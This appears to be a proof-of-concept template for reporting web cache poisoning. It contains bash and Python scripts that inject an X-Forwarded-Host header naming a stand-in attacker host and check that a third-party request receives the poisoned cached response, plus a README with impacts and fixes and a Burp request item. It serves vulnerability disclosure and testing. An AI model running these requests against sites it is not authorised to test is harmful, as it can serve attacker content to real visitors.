---
type: cache_poison
---

# Cache Poisoning PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
PATH="{ENDPOINT}"
CANARY="{CANARY}"
ATTACKER="evil.example.com.${CANARY}"
CB="?cb=${CANARY}"   # cache-key buster so we don't pollute production

show_cache_headers() {
  grep -iE '^(x-cache|cache-control|age|cf-cache-status|x-served-by|fastly-debug-cache|vary):' "$1" || true
}

echo "=== Step 1: Baseline (no poison) ==="
curl -sSi -o /tmp/cp_base.head "${TARGET}${PATH}${CB}"
show_cache_headers /tmp/cp_base.head

echo "=== Step 2: Poisoning request (attacker session) ==="
curl -sSi -o /tmp/cp_poison.head -H "X-Forwarded-Host: ${ATTACKER}" "${TARGET}${PATH}${CB}"
show_cache_headers /tmp/cp_poison.head
echo "--- body grep canary ---"
sed -n '/^\r$/,$p' /tmp/cp_poison.head | grep -F "${ATTACKER}" || echo "(no canary in body)"

echo "=== Step 3: Wait 2s for cache stabilization ==="
sleep 2

echo "=== Step 4: Third-party fetch (no attacker headers, fresh User-Agent) ==="
curl -sSi -o /tmp/cp_third.head -A "Mozilla/5.0 (third-party victim)" "${TARGET}${PATH}${CB}"
show_cache_headers /tmp/cp_third.head
echo "--- body grep canary ---"
if sed -n '/^\r$/,$p' /tmp/cp_third.head | grep -F "${ATTACKER}" >/dev/null; then
  echo "[VULNERABLE] canary present in third-party response — cache is poisoned"
  exit 0
fi
echo "[NOT_CONFIRMED] third-party response does not contain canary; cache key likely includes the unkeyed header"
exit 1
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

Cache Poisoning on {ENDPOINT}: an unkeyed header (X-Forwarded-Host) is
reflected into the cached response and served to subsequent visitors.
Uses a unique cache-buster query so we don't pollute the production cache key.
"""
import sys
import time

import requests

TARGET = "https://{TARGET_HOST}"
PATH = "{ENDPOINT}"
CANARY = "{CANARY}"
ATTACKER = f"evil.example.com.{CANARY}"
CB = f"?cb={CANARY}"


def show(label: str, r: requests.Response):
    cache = {k: v for k, v in r.headers.items()
             if k.lower() in {"x-cache", "cache-control", "age",
                              "cf-cache-status", "x-served-by", "vary"}}
    print(f"[{label}] status={r.status_code}  cache={cache}  "
          f"canary_in_body={ATTACKER in r.text}")


def main() -> int:
    s = requests.Session()

    base = s.get(f"{TARGET}{PATH}{CB}", timeout=15)
    show("baseline", base)

    poison = s.get(
        f"{TARGET}{PATH}{CB}",
        headers={"X-Forwarded-Host": ATTACKER},
        timeout=15,
    )
    show("poison  ", poison)

    if ATTACKER not in poison.text:
        print("[NOT_VULNERABLE] header not reflected in response body")
        return 1

    time.sleep(2)

    third = requests.get(  # fresh session, no attacker headers
        f"{TARGET}{PATH}{CB}",
        headers={"User-Agent": "Mozilla/5.0 (third-party victim)"},
        timeout=15,
    )
    show("third   ", third)

    if ATTACKER in third.text:
        print(f"\n[VULNERABLE] cache poisoned — third-party fetch returns canary {CANARY}")
        return 0
    print("\n[NOT_CONFIRMED] header is reflected but cache appears keyed on it")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Web Cache Poisoning (unkeyed header)
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The CDN / cache layer in front of `{TARGET_HOST}` does not include the
`X-Forwarded-Host` header in its cache key, but the origin reflects the
header value into the response body (or into a `Location`/`Link`/
`og:image` URL). An attacker who issues a single poisoning request can
cause every subsequent visitor of the same cache key to receive the
poisoned response.

The PoC uses a unique cache-buster (`?cb={CANARY}`) so the poison stays
on a synthetic key and **does not affect real production users**.

## Reproduction

### Prerequisites

- `python3 + requests` (or `curl`)
- A cache layer in front of `{TARGET_HOST}` (Cloudflare, Fastly, Akamai,
  Varnish, nginx proxy_cache, ...)

### Steps

1. Run `python3 poc.py`.
2. Step **baseline** shows the clean response with `X-Cache: HIT/MISS`.
3. Step **poison** sends `X-Forwarded-Host: evil.example.com.{CANARY}`;
   the response body should reflect this hostname.
4. Step **third** (no attacker headers, different User-Agent) returns the
   same poisoned body with `X-Cache: HIT` — proving the cache served the
   attacker's content to a third party.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Stored XSS** when the reflected value lands in an HTML / JS context.
- **Phishing** by replacing canonical URLs (`<link rel="canonical">`,
  password-reset links) on cached pages.
- **Cache-Poisoned DoS** by causing the origin to return 4xx/5xx and
  having the cache layer serve the error to all users.
- **Credential / session leak** when cached response includes another
  user's `Set-Cookie` due to misconfigured Vary.

## Suggested Fix

1. Stop honoring `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Scheme`,
   `X-Original-URL`, etc., at the origin unless they come from the
   trusted reverse proxy (validate source IP).
2. Add the consumed headers to the cache key via `Vary` **and** ensure
   the CDN respects `Vary` for those values.
3. Set `Cache-Control: private` (or `no-store`) for any response whose
   body depends on per-request headers.
4. Audit reflection: search the rendered HTML for `Host` / `Origin`
   / `Forwarded` substrings; either remove the reflection or escape it
   contextually.
5. Use a CDN feature that strips unknown `X-*` request headers at the
   edge before forwarding to origin.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}?cb={CANARY}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>GET</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[GET {ENDPOINT}?cb={CANARY} HTTP/1.1
Host: {TARGET_HOST}
X-Forwarded-Host: evil.example.com.{CANARY}

]]></request>
    <comment>Cache poisoning — X-Forwarded-Host reflection; verify third-party HIT</comment>
  </item>
</items>
```
